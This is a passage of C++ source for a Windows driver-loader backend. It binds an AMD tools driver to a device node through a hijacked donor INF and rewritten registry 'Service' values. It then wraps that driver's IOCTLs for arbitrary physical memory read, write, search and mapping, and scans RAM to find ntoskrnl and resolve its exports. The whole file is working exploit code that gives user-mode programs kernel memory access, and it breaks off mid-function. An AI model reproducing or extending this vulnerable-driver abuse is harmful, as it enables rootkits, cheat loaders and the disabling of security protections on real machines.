#include "AmdBackend.h"
#include "ServiceUtils.h"

#define WIN32_LEAN_AND_MEAN
#define NOMINMAX
#include <Windows.h>
#include <cfgmgr32.h>
#include <newdev.h>
#include <psapi.h>
#include <setupapi.h>

#include <algorithm>
#include <cmath>
#include <cstring>
#include <functional>
#include <fstream>
#include <iterator>
#include <map>
#include <string>
#include <utility>
#include <vector>

#pragma comment( lib, "cfgmgr32.lib" )
#pragma comment( lib, "newdev.lib" )
#pragma comment( lib, "psapi.lib" )
#pragma comment( lib, "setupapi.lib" )

namespace dl
{
    namespace
    {
        constexpr uint32_t kIoctlVersion = 0xFFF02800;
        constexpr uint32_t kIoctlPhysRead = 0xFFF0281C;
        constexpr uint32_t kIoctlPhysWrite = 0xFFF02820;
        constexpr uint32_t kIoctlPhysSearch = 0xFFF02824;
        constexpr uint32_t kIoctlMapPhys = 0xFFF028A4;
        constexpr uint32_t kIoctlUnmapPhys = 0xFFF028A8;
        constexpr uint32_t kIoctlAllocContig = 0xFFF028AC;
        constexpr uint32_t kIoctlFreeContig = 0xFFF028B0;

        constexpr uint32_t kPoolTypeNonPaged = 0;

        constexpr GUID kInterfaceGuid =
        { 0x1232175b, 0x1c34, 0x41fd, { 0xb1, 0x01, 0x34, 0x2d, 0x47, 0xb8, 0x28, 0xac } };

        struct PhysBlockRequest
        {
            uint64_t physicalAddress;
            uint16_t width;
            uint16_t status;
            uint8_t data[ 0x100 ];
        };

        struct MapPhysRequest
        {
            uint64_t physicalAddress;
            uint32_t length;
            uint32_t status;
            uint64_t poolCtx;
            void* userVa;
            uint8_t cacheType;
            uint8_t pad[ 0x10 ];
        };

        struct SearchRequest
        {
            uint32_t baseLow;
            uint32_t baseHigh;
            uint64_t matchPhysical;
            uint32_t windowSize;
            uint32_t stride;
            uint32_t patternLength;
            uint32_t readLength;
            uint16_t status;
            uint8_t pattern[ 0x100 ];
            uint8_t readBack[ 0x2000 ];
        };
        static_assert( sizeof( SearchRequest ) == 0x2128, "SearchRequest layout" );

        struct AllocContigRequest
        {
            uint64_t lowestAddress;
            uint64_t highestAddress;
            uint64_t physicalAddress;
            uint64_t poolCtx;
            uint64_t mdlPointer;
            uint64_t kernelVa;
            uint32_t totalPages;
            uint16_t status;
            uint16_t cacheType;
        };
        static_assert( sizeof( AllocContigRequest ) == 0x38, "AllocContigRequest layout" );

        struct UnmapRequest
        {
            uint64_t poolCtx;
            uint32_t pad0;
        };

        bool ReadFileAll( const std::string& path, std::vector<uint8_t>& out )
        {
            std::ifstream f( path.c_str( ), std::ios::binary );
            if ( !f )
                return false;
            out.assign( std::istreambuf_iterator<char>( f ), std::istreambuf_iterator<char>( ) );
            return !out.empty( );
        }
    }

    AmdBackend::~AmdBackend( )
    {
        Close( );
    }

    namespace
    {
        BOOL IsElevated( )
        {
            HANDLE token = nullptr;
            if ( !OpenProcessToken( GetCurrentProcess( ), TOKEN_QUERY, &token ) )
                return FALSE;
            TOKEN_ELEVATION elev = { };
            DWORD size = 0;
            const BOOL ok = GetTokenInformation( token, TokenElevation,
                                                 &elev, sizeof( elev ), &size )
                            && elev.TokenIsElevated;
            CloseHandle( token );
            return ok;
        }
    }

    bool AmdBackend::Open( const std::string& sysPath,
                           const std::string& donorInfPath,
                           std::string& error )
    {
        serviceName_ = ServiceUtils::RandomName( );
        devnode_ = "Root\\AmdTools64";

        ServiceUtils::TearDown( "AmdTools64", "", false );

        std::string devicePath;
        std::string stagedPath;
        if ( !ServiceUtils::BringUp( sysPath, serviceName_, devicePath, stagedPath ) )
        {
            error = "cannot bring up the backend service";
            return false;
        }
        stagedPath_ = stagedPath;
        ownedService_ = true;

        wchar_t donorInf[ MAX_PATH * 2 ] = { };
        MultiByteToWideChar( CP_UTF8, 0, donorInfPath.c_str( ), -1, donorInf, MAX_PATH * 2 );

        wchar_t storeInf[ MAX_PATH * 2 ] = { };
        if ( !SetupCopyOEMInfW( donorInf, nullptr, SPOST_NONE, 0, storeInf, MAX_PATH * 2, nullptr, nullptr ) )
        {
            const DWORD gle = GetLastError( );
            char msg[ 200 ];
            sprintf_s( msg, "donor INF staging failed (err=%lu, elevated=%d)",
                       ( unsigned long ) gle,
                       ( int ) ( IsElevated( ) ? 1 : 0 ) );
            error = msg;
            Close( );
            return false;
        }

        DEVINST parent = 0;
        if ( CM_Locate_DevNodeW( &parent, nullptr, CM_LOCATE_DEVNODE_NORMAL ) != CR_SUCCESS )
        {
            error = "CM_Locate_DevNodeW failed";
            Close( );
            return false;
        }

        wchar_t instance[ ] = L"Root\\AmdTools64\\0000";
        wchar_t donorHwid[ ] = L"Root\\PawnIO";
        DEVINST dev = 0;

        CONFIGRET locRet = CM_Locate_DevNodeW( &dev, instance, CM_LOCATE_DEVNODE_NORMAL );
        if ( locRet == CR_SUCCESS )
        {
            CM_Disable_DevNode( dev, 0 );
            CM_Query_And_Remove_SubTreeW( dev, nullptr, nullptr, 0, CM_REMOVE_NO_RESTART );
            Sleep( 1000 );
        }

        for ( int attempt = 0; attempt < 2; ++attempt )
        {
            DEVINSTID_W instanceId = instance;
            CONFIGRET cr = CM_Create_DevNodeW( &dev, instanceId, parent, CM_CREATE_DEVNODE_NORMAL );
            if ( cr != CR_SUCCESS )
            {
                CONFIGRET loc2 = CM_Locate_DevNodeW( &dev, instance, CM_LOCATE_DEVNODE_NORMAL );
                if ( loc2 != CR_SUCCESS )
                {
                    char msg[ 128 ];
                    sprintf_s( msg, "devnode create rc=0x%X locate rc=0x%X", cr, loc2 );
                    error = msg;
                    Close( );
                    return false;
                }
            }

            CONFIGRET addRet = CM_Add_IDW( dev, donorHwid, CM_ADD_ID_HARDWARE );
            if ( addRet != CR_SUCCESS )
            {
                char msg[ 128 ];
                sprintf_s( msg, "CM_Add_IDW rc=0x%X dev=0x%X attempt=%d", addRet, dev, attempt );
                error = msg;
                Close( );
                return false;
            }

            BOOL reboot = FALSE;
            BOOL updOk = UpdateDriverForPlugAndPlayDevicesW( nullptr, donorHwid, storeInf,
                                                INSTALLFLAG_FORCE, &reboot );
            if ( log )
            {
                char msg[ 160 ];
                sprintf_s( msg, "UpdateDriver rc=%d err=%lu inf=%S", updOk, GetLastError( ), storeInf );
                log( msg, logCtx );
            }

            CM_Setup_DevNode( dev, CM_SETUP_DEVNODE_READY );

            HKEY enumKey = nullptr;
            const std::wstring enumPath = std::wstring( L"SYSTEM\\CurrentControlSet\\Enum\\" ) + instance;
            if ( RegOpenKeyExW( HKEY_LOCAL_MACHINE, enumPath.c_str( ), 0, KEY_READ | KEY_SET_VALUE, &enumKey ) == ERROR_SUCCESS )
            {
                wchar_t driverValue[ 128 ] = { };
                DWORD size = sizeof( driverValue );
                DWORD type = 0;
                for ( int poll = 0; poll < 12; ++poll )
                {
                    if ( RegQueryValueExW( enumKey, L"Driver", nullptr, &type, ( LPBYTE ) driverValue, &size ) == ERROR_SUCCESS && driverValue[ 0 ] )
                        break;
                    Sleep( 1000 );
                }

                if ( !driverValue[ 0 ] )
                {
                    if ( log )
                        log( "Driver value never appeared - donor bind failed", logCtx );
                    RegCloseKey( enumKey );
                    CM_Query_And_Remove_SubTreeW( dev, nullptr, nullptr, 0, CM_REMOVE_NO_RESTART );
                    Sleep( 1000 );
                    continue;
                }

                if ( log )
                {
                    char msg[ 160 ];
                    sprintf_s( msg, "bound: Driver=%S", driverValue );
                    log( msg, logCtx );
                }

                if ( driverValue[ 0 ] )
                {
                    std::wstring wideService( serviceName_.begin( ), serviceName_.end( ) );
                    RegSetKeyValueW( enumKey, nullptr, L"Service", REG_SZ, wideService.c_str( ), ( DWORD ) ( ( wideService.size( ) + 1 ) * sizeof( wchar_t ) ) );

                    HKEY classKey = nullptr;
                    const std::wstring classPath = L"SYSTEM\\CurrentControlSet\\Control\\Class\\" + std::wstring( driverValue );
                    if ( RegOpenKeyExW( HKEY_LOCAL_MACHINE, classPath.c_str( ), 0, KEY_SET_VALUE, &classKey ) == ERROR_SUCCESS )
                    {
                        RegSetKeyValueW( classKey, nullptr, L"Service", REG_SZ, wideService.c_str( ), ( DWORD ) ( ( wideService.size( ) + 1 ) * sizeof( wchar_t ) ) );
                        RegCloseKey( classKey );
                    }
                    RegCloseKey( enumKey );

                    CM_Disable_DevNode( dev, 0 );
                    Sleep( 800 );
                    CM_Enable_DevNode( dev, 0 );
                    Sleep( 2000 );
                    break;
                }
                RegCloseKey( enumKey );
            }

            CM_Query_And_Remove_SubTreeW( dev, nullptr, nullptr, 0, CM_REMOVE_NO_RESTART );
            Sleep( 1000 );
        }

        wchar_t interfacePath[ 512 ] = { };
        DEVINSTID_W instanceForList = instance;
        for ( int poll = 0; poll < 8; ++poll )
        {
            if ( CM_Get_Device_Interface_ListW( ( LPGUID ) &kInterfaceGuid, instanceForList,
                                                interfacePath, 512, CM_GET_DEVICE_INTERFACE_LIST_PRESENT ) == CR_SUCCESS
                 && interfacePath[ 0 ] )
                break;
            interfacePath[ 0 ] = 0;
            Sleep( 1000 );
        }

        if ( !interfacePath[ 0 ] )
        {
            ULONG st = 0, pb = 0;
            DEVINST chk = 0;
            CM_Locate_DevNodeW( &chk, instance, CM_LOCATE_DEVNODE_NORMAL );
            if ( chk )
                CM_Get_DevNode_Status( &st, &pb, chk, 0 );
            char msg[ 160 ];
            sprintf_s( msg, "interface absent: dnStatus=0x%X problem=%u", st, pb );
            error = msg;
            Close( );
            return false;
        }

        if ( log )
        {
            char msg[ 256 ];
            sprintf_s( msg, "interface: %S", interfacePath );
            log( msg, logCtx );
        }

        device_ = CreateFileW( interfacePath, GENERIC_READ | GENERIC_WRITE, 0, nullptr,
                               OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr );
        if ( device_ == INVALID_HANDLE_VALUE )
        {
            device_ = nullptr;
            char msg[ 160 ];
            sprintf_s( msg, "cannot open interface (err=%lu)", GetLastError( ) );
            error = msg;
            Close( );
            return false;
        }

        LPVOID modules[ 1024 ] = { };
        DWORD bytes = 0;
        if ( EnumDeviceDrivers( modules, sizeof( modules ), &bytes ) )
        {
            ntoskrnlBase_ = ( uint64_t ) modules[ 0 ];
        }
        if ( !ntoskrnlBase_ )
        {
            error = "cannot locate ntoskrnl";
            Close( );
            return false;
        }

        if ( !BootstrapNtoskrnlPhysical( error ) )
        {
            Close( );
            return false;
        }

        return true;
    }

    void AmdBackend::Close( )
    {
        if ( device_ )
        {
            CloseHandle( ( HANDLE ) device_ );
            device_ = nullptr;
        }

        if ( !devnode_.empty( ) )
        {
            DEVINSTID_W instance = const_cast<DEVINSTID_W >( L"Root\\AmdTools64\\0000" );
            DEVINST dev = 0;
            if ( CM_Locate_DevNodeW( &dev, instance, CM_LOCATE_DEVNODE_NORMAL ) == CR_SUCCESS )
            {
                CM_Disable_DevNode( dev, 0 );
                CM_Query_And_Remove_SubTreeW( dev, nullptr, nullptr, 0, CM_REMOVE_NO_RESTART );
            }
            devnode_.clear( );
        }

        if ( ownedService_ )
        {
            ServiceUtils::TearDown( serviceName_, stagedPath_, true );
            ownedService_ = false;
        }

        ntoskrnlBase_ = 0;
        ntoskrnlPhys_ = 0;
    }

    uint32_t AmdBackend::Version( )
    {
        uint32_t version = 0;
        DWORD returned = 0;
        if ( !DeviceIoControl( ( HANDLE ) device_, kIoctlVersion,
                               &version, sizeof( version ),
                               &version, sizeof( version ),
                               &returned, nullptr ) )
            return 0;
        return version;
    }

    bool AmdBackend::PhysRead( uint64_t physicalAddress, void* buffer, uint16_t length )
    {
        if ( !physicalAddress || !buffer || !length || length > 0x100 )
            return false;

        PhysBlockRequest req = { };
        req.physicalAddress = physicalAddress;
        req.width = length;

        DWORD returned = 0;
        if ( !DeviceIoControl( ( HANDLE ) device_, kIoctlPhysRead,
                               &req, sizeof( req ),
                               &req, sizeof( req ),
                               &returned, nullptr ) )
            return false;
        if ( req.status != 0 )
            return false;

        memcpy( buffer, req.data, length );
        return true;
    }

    bool AmdBackend::PhysWrite( uint64_t physicalAddress, const void* buffer, uint16_t length )
    {
        if ( !physicalAddress || !buffer || !length || length > 0x100 )
            return false;

        PhysBlockRequest req = { };
        req.physicalAddress = physicalAddress;
        req.width = length;
        memcpy( req.data, buffer, length );

        DWORD returned = 0;
        if ( !DeviceIoControl( ( HANDLE ) device_, kIoctlPhysWrite,
                               &req, sizeof( req ),
                               &req, sizeof( req ),
                               &returned, nullptr ) )
            return false;

        return req.status == 0;
    }

    bool AmdBackend::PhysSearch( uint64_t baseAddress,
                                 uint32_t windowSize,
                                 uint32_t stride,
                                 const void* pattern,
                                 uint16_t patternLength,
                                 uint64_t& outMatchPhysical,
                                 void* outBuffer,
                                 uint16_t readLength )
    {
        if ( patternLength > 0x100 || readLength > 0x2000 )
            return false;

        SearchRequest req = { };
        req.baseLow = ( uint32_t ) ( baseAddress & 0xFFFFFFFF );
        req.baseHigh = ( uint32_t ) ( baseAddress >> 32 );
        req.windowSize = windowSize;
        req.stride = stride;
        req.patternLength = patternLength;
        req.readLength = readLength;
        memcpy( req.pattern, pattern, patternLength );

        DWORD returned = 0;
        BOOL ok = DeviceIoControl( ( HANDLE ) device_, kIoctlPhysSearch,
                                   &req, sizeof( req ),
                                   &req, sizeof( req ),
                                   &returned, nullptr );

        static int diagCount = 0;
        if ( diagCount < 3 && log )
        {
            char msg[ 200 ];
            sprintf_s( msg, "search[%d]: base=%llX win=%u stride=%u patLen=%u ok=%d err=%lu matchPhys=%llX status=%u",
                       diagCount, ( unsigned long long ) baseAddress, windowSize, stride,
                       patternLength, ok, ok ? 0 : GetLastError( ),
                       ( unsigned long long ) req.matchPhysical, ( unsigned ) req.status );
            log( msg, logCtx );
            ++diagCount;
        }

        if ( !ok )
            return false;
        if ( req.matchPhysical == 0 )
            return false;

        outMatchPhysical = req.matchPhysical;
        if ( outBuffer && readLength )
            memcpy( outBuffer, req.readBack, readLength );
        return true;
    }

    bool AmdBackend::MapPhysical( uint64_t physicalAddress,
                                  uint32_t length,
                                  uint8_t cacheType,
                                  uint64_t& outPoolCtx,
                                  void*& outUserVa )
    {
        MapPhysRequest req = { };
        req.physicalAddress = physicalAddress;
        req.length = length;
        req.cacheType = cacheType;

        DWORD returned = 0;
        BOOL ok = DeviceIoControl( ( HANDLE ) device_, kIoctlMapPhys,
                                   &req, sizeof( req ),
                                   &req, sizeof( req ),
                                   &returned, nullptr );

        static int diagCount = 0;
        if ( diagCount < 3 && log )
        {
            char msg[ 200 ];
            sprintf_s( msg, "map[%d]: pa=%llX len=%u cache=%u ok=%d err=%lu status=%u ctx=%llX va=%p",
                       diagCount, ( unsigned long long ) physicalAddress, length,
                       ( unsigned ) cacheType, ok, ok ? 0 : GetLastError( ),
                       ( unsigned ) req.status,
                       ( unsigned long long ) req.poolCtx, req.userVa );
            log( msg, logCtx );
            ++diagCount;
        }

        if ( !ok )
            return false;
        if ( req.status != 0 )
            return false;

        outPoolCtx = req.poolCtx;
        outUserVa = req.userVa;
        return true;
    }

    bool AmdBackend::UnmapPhysical( uint64_t poolCtx )
    {
        UnmapRequest req = { };
        req.poolCtx = poolCtx;

        DWORD returned = 0;
        return DeviceIoControl( ( HANDLE ) device_, kIoctlUnmapPhys,
                                &req, sizeof( req ),
                                &req, sizeof( req ),
                                &returned, nullptr ) != FALSE;
    }

    bool AmdBackend::AllocateContiguous( uint32_t pageCount,
                                         uint8_t cacheType,
                                         uint64_t& outPoolCtx,
                                         uint64_t& outPhysical,
                                         uint64_t& outKernelVa )
    {
        AllocContigRequest req = { };
        req.highestAddress = 0xFFFFFFFFFFFFF000ULL;
        req.totalPages = pageCount;
        req.cacheType = cacheType;

        DWORD returned = 0;
        if ( !DeviceIoControl( ( HANDLE ) device_, kIoctlAllocContig,
                               &req, sizeof( req ),
                               &req, sizeof( req ),
                               &returned, nullptr ) )
            return false;

        if ( log )
        {
            char msg[ 400 ];
            sprintf_s( msg,
                       "allocContig raw: +00=%016llX +08=%016llX +10=%016llX +18=%016llX "
                       "+20=%016llX +28=%016llX +30=%08X +34=%04X +36=%04X",
                       ( unsigned long long ) * ( uint64_t* ) ( ( uint8_t* ) &req + 0x00 ),
                       ( unsigned long long ) * ( uint64_t* ) ( ( uint8_t* ) &req + 0x08 ),
                       ( unsigned long long ) * ( uint64_t* ) ( ( uint8_t* ) &req + 0x10 ),
                       ( unsigned long long ) * ( uint64_t* ) ( ( uint8_t* ) &req + 0x18 ),
                       ( unsigned long long ) * ( uint64_t* ) ( ( uint8_t* ) &req + 0x20 ),
                       ( unsigned long long ) * ( uint64_t* ) ( ( uint8_t* ) &req + 0x28 ),
                       ( unsigned ) * ( uint32_t* ) ( ( uint8_t* ) &req + 0x30 ),
                       ( unsigned ) * ( uint16_t* ) ( ( uint8_t* ) &req + 0x34 ),
                       ( unsigned ) * ( uint16_t* ) ( ( uint8_t* ) &req + 0x36 ) );
            log( msg, logCtx );
        }

        if ( req.status != 0 )
            return false;

        outPoolCtx = req.poolCtx;
        outPhysical = req.physicalAddress;
        outKernelVa = req.kernelVa;
        return outKernelVa != 0;
    }

    bool AmdBackend::FreeContiguous( uint64_t poolCtx, uint32_t pageCount )
    {
        AllocContigRequest req = { };
        req.poolCtx = poolCtx;
        req.totalPages = pageCount;

        DWORD returned = 0;
        return DeviceIoControl( ( HANDLE ) device_, kIoctlFreeContig,
                                &req, sizeof( req ),
                                &req, sizeof( req ),
                                &returned, nullptr ) != FALSE;
    }

    bool AmdBackend::QueryPhysicalRanges( )
    {
        if ( ramRangesTried_ )
            return !ramRanges_.empty( );
        ramRangesTried_ = true;

        HKEY key = nullptr;
        if ( RegOpenKeyExA( HKEY_LOCAL_MACHINE,
                            "HARDWARE\\RESOURCEMAP\\System Resources\\Physical Memory",
                            0, KEY_READ, &key ) != ERROR_SUCCESS )
            return false;

        DWORD type = 0;
        DWORD size = 0;
        if ( RegQueryValueExA( key, ".Translated", nullptr, &type,
                               nullptr, &size ) != ERROR_SUCCESS || size < 16 )
        {
            RegCloseKey( key );
            return false;
        }

        std::vector<BYTE> buf( size );
        if ( RegQueryValueExA( key, ".Translated", nullptr, &type,
                               buf.data( ), &size ) != ERROR_SUCCESS )
        {
            RegCloseKey( key );
            return false;
        }
        RegCloseKey( key );

        if ( size < 40 )
            return false;

        const size_t headerOptions[ ] = { 20, 16, 12 };

        bool parsedOk = false;
        size_t bestHeader = 0;
        uint64_t bestTotal = 0;
        std::vector<std::pair<uint64_t, uint64_t>> bestRanges;
        std::vector<std::pair<uint64_t, uint32_t>> bestTypes;

        for ( size_t header : headerOptions )
        {
            if ( header + 20 > size )
                continue;

            std::vector<std::pair<uint64_t, uint64_t>> ranges;
            std::vector<std::pair<uint64_t, uint32_t>> types;
            uint64_t totalBytes = 0;
            size_t p = header;

            while ( p + 20 <= size )
            {
                const BYTE dType = buf[ p ];
                const uint16_t dFlags = * ( uint16_t* ) ( buf.data( ) + p + 2 );
                uint64_t start = * ( uint64_t* ) ( buf.data( ) + p + 4 );
                uint64_t length = * ( uint32_t* ) ( buf.data( ) + p + 12 );

                if ( dType == 7 )
                {
                    const uint64_t shift = ( dFlags & 0x0200 ) ? 8
                                         : ( dFlags & 0x0400 ) ? 16
                                         : ( dFlags & 0x0800 ) ? 24 : 0;
                    length <<= shift;
                }

                const bool plausible =
                    ( dType == 3 || dType == 7 ) &&
                    length >= 0x1000 &&
                    length <= 0x10000000000ULL &&
                    ( start & 0xFFF ) == 0 &&
                    start < 0x10000000000ULL &&
                    start + length <= 0x10000000000ULL;

                if ( plausible )
                {
                    bool dup = false;
                    for ( const auto& r : ranges )
                    {
                        if ( r.first == start )
                        {
                            dup = true;
                            break;
                        }
                    }

                    if ( !dup )
                    {
                        ranges.push_back( { start, length } );
                        types.push_back( { start, ( uint32_t ) dType } );
                        totalBytes += length;
                    }

                    p += 20;
                }
                else
                {
                    p += 4;
                }
            }

            if ( totalBytes >= ( 512ull << 20 ) && ranges.size( ) >= 2 )
            {
                bestRanges = std::move( ranges );
                bestTypes = std::move( types );
                bestTotal = totalBytes;
                bestHeader = header;
                parsedOk = true;
                break;
            }
        }

        if ( !parsedOk )
            return false;

        ramRanges_ = std::move( bestRanges );
        std::sort( ramRanges_.begin( ), ramRanges_.end( ) );

        if ( log )
        {
            char msg[ 160 ];
            sprintf_s( msg, "phys RAM map: %u ranges (hdr %u, resync walk), total %llu MB, top=%llX",
                       ( unsigned ) ramRanges_.size( ),
                       ( unsigned ) bestHeader,
                       ( unsigned long long ) ( bestTotal >> 20 ),
                       ( unsigned long long ) ramRanges_.back( ).first +
                           ramRanges_.back( ).second );
            log( msg, logCtx );


            for ( const auto& t : bestTypes )
            {
                char rmsg[ 140 ];
                sprintf_s( rmsg, "  RAM range: start=%llX type=%u",
                           ( unsigned long long ) t.first,
                           ( unsigned ) t.second );
                log( rmsg, logCtx );
            }
        }

        return true;
    }

    bool AmdBackend::ForEachRamPage( const std::function<void( uint64_t )>& fn,
                                     uint64_t floorAddress )
    {
        if ( !QueryPhysicalRanges( ) )
            return false;

        for ( const auto& range : ramRanges_ )
        {
            uint64_t start = ( range.first + 0xFFF ) & ~0xFFFULL;
            if ( start < floorAddress )
                start = floorAddress;
            const uint64_t end = range.first + range.second;

            for ( uint64_t pa = start; pa + 0x1000 <= end; pa += 0x1000 )
                fn( pa );
        }

        return true;
    }

    bool AmdBackend::ResolveInMemoryExportRva( const char* funcName, uint64_t& rvaOut )
    {
        if ( ntoskrnlPhys_ == 0 )
            return false;

        uint8_t hdr[ 0x400 ] = { };
        bool hdrOk = PhysRead( ntoskrnlPhys_, hdr, 0x100 );

        for ( uint32_t off = 0x100; hdrOk && off < 0x400; off += 0x100 )
            hdrOk = PhysRead( ntoskrnlPhys_ + off, hdr + off, 0x100 );

        if ( !hdrOk )
            return false;

        const auto dos = ( const IMAGE_DOS_HEADER* ) hdr;
        if ( dos->e_magic != IMAGE_DOS_SIGNATURE || dos->e_lfanew > 0x380 )
            return false;

        const auto n = ( const IMAGE_NT_HEADERS64* ) ( hdr + dos->e_lfanew );
        if ( n->Signature != IMAGE_NT_SIGNATURE )
            return false;

        const uint32_t exportRva = n->OptionalHeader
            .DataDirectory[ IMAGE_DIRECTORY_ENTRY_EXPORT ].VirtualAddress;
        if ( !exportRva )
            return false;

        uint8_t dir[ 0x28 ] = { };
        if ( !PhysRead( ntoskrnlPhys_ + exportRva, dir, 0x28 ) )
            return false;

        const uint32_t namesRva = * ( uint32_t* ) ( dir + 0x20 );
        const uint32_t ordinalsRva = * ( uint32_t* ) ( dir + 0x24 );
        const uint32_t functionsRva = * ( uint32_t* ) ( dir + 0x1C );
        const uint32_t count = * ( uint32_t* ) ( dir + 0x18 );

        for ( uint32_t base = 0; base < count; base += 64 )
        {
            const uint32_t batch = ( count - base ) < 64 ? ( count - base ) : 64;
            uint8_t nameRvas[ 0x100 ] = { };
            if ( !PhysRead( ntoskrnlPhys_ + namesRva + base * 4, nameRvas, batch * 4 ) )
                continue;

            for ( uint32_t i = 0; i < batch; ++i )
            {
                const uint32_t nameRva = * ( uint32_t* ) ( nameRvas + i * 4 );
                if ( !nameRva )
                    continue;

                char name[ 64 ] = { };
                if ( !PhysRead( ntoskrnlPhys_ + nameRva, name, sizeof( name ) - 1 ) )
                    continue;

                if ( strcmp( name, funcName ) != 0 )
                    continue;

                uint8_t ordAndFn[ 8 ] = { };
                if ( !PhysRead( ntoskrnlPhys_ + ordinalsRva + ( base + i ) * 2, ordAndFn, 2 ) )
                    return false;

                const uint16_t ordinal = * ( uint16_t* ) ordAndFn;

                if ( !PhysRead( ntoskrnlPhys_ + functionsRva + ordinal * 4, ordAndFn + 2, 4 ) )
                    return false;

                rvaOut = * ( uint32_t* ) ( ordAndFn + 2 );
                return rvaOut != 0;
            }
        }

        return false;
    }

    bool AmdBackend::BootstrapNtoskrnlPhysical( std::string& error )
    {
        std::vector<uint8_t> image;
        char sysDir[ MAX_PATH ] = { };
        GetSystemDirectoryA( sysDir, MAX_PATH );
        if ( !ReadFileAll( std::string( sysDir ) + "\\ntoskrnl.exe", image ) )
        {
            error = "cannot read ntoskrnl.exe from disk";
            return false;
        }

        const auto dos = ( IMAGE_DOS_HEADER* ) image.data( );
        const auto nt = ( IMAGE_NT_HEADERS64* ) ( image.data( ) + dos->e_lfanew );

        uint8_t signature[ 0x100 ] = { };
        const uint32_t headerBytes = ( nt->OptionalHeader.SizeOfHeaders < ( uint32_t ) sizeof( signature ) )
                                   ? nt->OptionalHeader.SizeOfHeaders
                                   : ( uint32_t ) sizeof( signature );
        memcpy( signature, image.data( ), headerBytes );

        std::vector<std::vector<uint8_t>> signatures;
        signatures.emplace_back( signature, signature + 0x100 );

        {
            char windir[ MAX_PATH ] = { };
            GetWindowsDirectoryA( windir, MAX_PATH );

            std::string pattern = std::string( windir ) + "\\WinSxS\\amd64_microsoft-windows-os-kernel_*";
            WIN32_FIND_DATAA fd = { };
            HANDLE find = FindFirstFileA( pattern.c_str( ), &fd );

            if ( find != INVALID_HANDLE_VALUE )
            {
                do
                {
                    if ( fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY )
                    {
                        std::string path = std::string( windir ) + "\\WinSxS\\" +
                                           fd.cFileName + "\\ntoskrnl.exe";
                        std::vector<uint8_t> extra;

                        if ( ReadFileAll( path, extra ) && extra.size( ) >= 0x100 )
                        {
                            std::vector<uint8_t> head( extra.begin( ), extra.begin( ) + 0x100 );
                            bool dup = false;

                            for ( const auto& s : signatures )
                            {
                                if ( memcmp( s.data( ), head.data( ), 0x100 ) == 0 )
                                {
                                    dup = true;
                                    break;
                                }
                            }

                            if ( !dup )
                                signatures.push_back( std::move( head ) );
                        }
                    }
                }
                while ( FindNextFileA( find, &fd ) );

                FindClose( find );
            }

            if ( log )
            {
                char msg[ 128 ];
                sprintf_s( msg, "kernel header signatures loaded: %u (system32 + WinSxS builds)",
                           ( unsigned ) signatures.size( ) );
                log( msg, logCtx );
            }
        }

        const auto looksLikeNtoskrnl = [ ] ( const uint8_t* hdr ) -> bool
        {
            const auto dos = ( const IMAGE_DOS_HEADER* ) hdr;
            if ( dos->e_magic != IMAGE_DOS_SIGNATURE )
                return false;
            if ( dos->e_lfanew < 0x40 || dos->e_lfanew > 0x380 )
                return false;

            const auto n = ( const IMAGE_NT_HEADERS64* ) ( hdr + dos->e_lfanew );
            if ( n->Signature != IMAGE_NT_SIGNATURE )
                return false;
            if ( n->FileHeader.Machine != IMAGE_FILE_MACHINE_AMD64 )
                return false;
            if ( n->OptionalHeader.Magic != IMAGE_NT_OPTIONAL_HDR64_MAGIC )
                return false;
            if ( n->OptionalHeader.Subsystem != IMAGE_SUBSYSTEM_NATIVE )
                return false;
            if ( n->FileHeader.NumberOfSections < 6 )
                return false;

            const uint32_t soi = n->OptionalHeader.SizeOfImage;
            if ( soi < 0x400000 || soi > 0x2000000 )
                return false;

            return true;
        };

        if ( log )
        {
            char msg[ 128 ];
            sprintf_s( msg, "ntoskrnl boot: base=%llX scanning %u-byte header via phys map",
                       ( unsigned long long ) ntoskrnlBase_, headerBytes );
            log( msg, logCtx );
        }

        uint64_t match = 0;
        uint64_t skewMatch = 0;
        bool skewSeen = false;
        bool found = false;
        uint64_t readFails = 0;
        uint64_t checked = 0;
        uint32_t loggedSkewDiagnostics = 0;
        bool loggedChunk1Fail = false;
        bool loggedChunk2Fail = false;
        uint32_t biggestImg = 0;
        uint64_t biggestImgPa = 0;
        uint16_t biggestImgSub = 0xFFFF;

        const auto checkPage = [ & ] ( uint64_t pa ) -> bool
        {
            uint16_t mz = 0;
            if ( !PhysRead( pa, &mz, 2 ) )
                return false;

            if ( mz != 0x5A4D )
                return true;
            ++checked;
            uint8_t header[ 0x400 ] = { };
            bool hdrOk = PhysRead( pa, header, 0x100 );

            if ( !hdrOk && log && !loggedChunk1Fail )
            {
                loggedChunk1Fail = true;
                char msg[ 160 ];
                sprintf_s( msg, "hdr read FAIL chunk1 at %llX (0x100 byte read rejected)",
                           ( unsigned long long ) pa );
                log( msg, logCtx );
            }

            for ( uint32_t off = 0x100; hdrOk && off < 0x400; off += 0x100 )
            {
                hdrOk = PhysRead( pa + off, header + off, 0x100 );

                if ( !hdrOk && log && loggedChunk2Fail )
                    break;

                if ( !hdrOk && log && !loggedChunk2Fail )
                {
                    loggedChunk2Fail = true;
                    char msg[ 160 ];
                    sprintf_s( msg, "hdr read FAIL chunk at %llX +0x%X",
                               ( unsigned long long ) pa, ( unsigned ) off );
                    log( msg, logCtx );
                    break;
                }
            }

            if ( !hdrOk )
                return true;

            for ( const auto& sig : signatures )
            {
                if ( memcmp( header, sig.data( ), 0x100 ) != 0 )
                    continue;

                const bool exactDisk = ( memcmp( header, signature, headerBytes ) == 0 );
                match = pa;
                found = true;

                if ( !exactDisk )
                    ntoskrnlSkew_ = true;

                return true;
            }

            if ( !skewMatch && looksLikeNtoskrnl( header ) )
            {
                skewMatch = pa;
                skewSeen = true;
                return true;
            }

            const auto d = ( const IMAGE_DOS_HEADER* ) header;
            uint32_t img2 = 0;
            uint16_t sub2 = 0xFFFF;

            if ( d->e_lfanew >= 0x40 && d->e_lfanew <= 0x380 )
            {
                const auto nh2 = ( const IMAGE_NT_HEADERS64* ) ( header + d->e_lfanew );
                img2 = nh2->OptionalHeader.SizeOfImage;
                sub2 = nh2->OptionalHeader.Subsystem;

                if ( img2 > biggestImg )
                {
                    biggestImg = img2;
                    biggestImgPa = pa;
                    biggestImgSub = sub2;
                }
            }

            if ( log && loggedSkewDiagnostics < 40 &&
                 ( sub2 == 1 || img2 > 0x400000 ) )
            {
                ++loggedSkewDiagnostics;
                char msg[ 240 ];
                sprintf_s( msg, "MZ hit %llX: lfanew=%X mach=%04X sec=%u img=%X sub=%u",
                           ( unsigned long long ) pa,
                           ( unsigned ) d->e_lfanew,
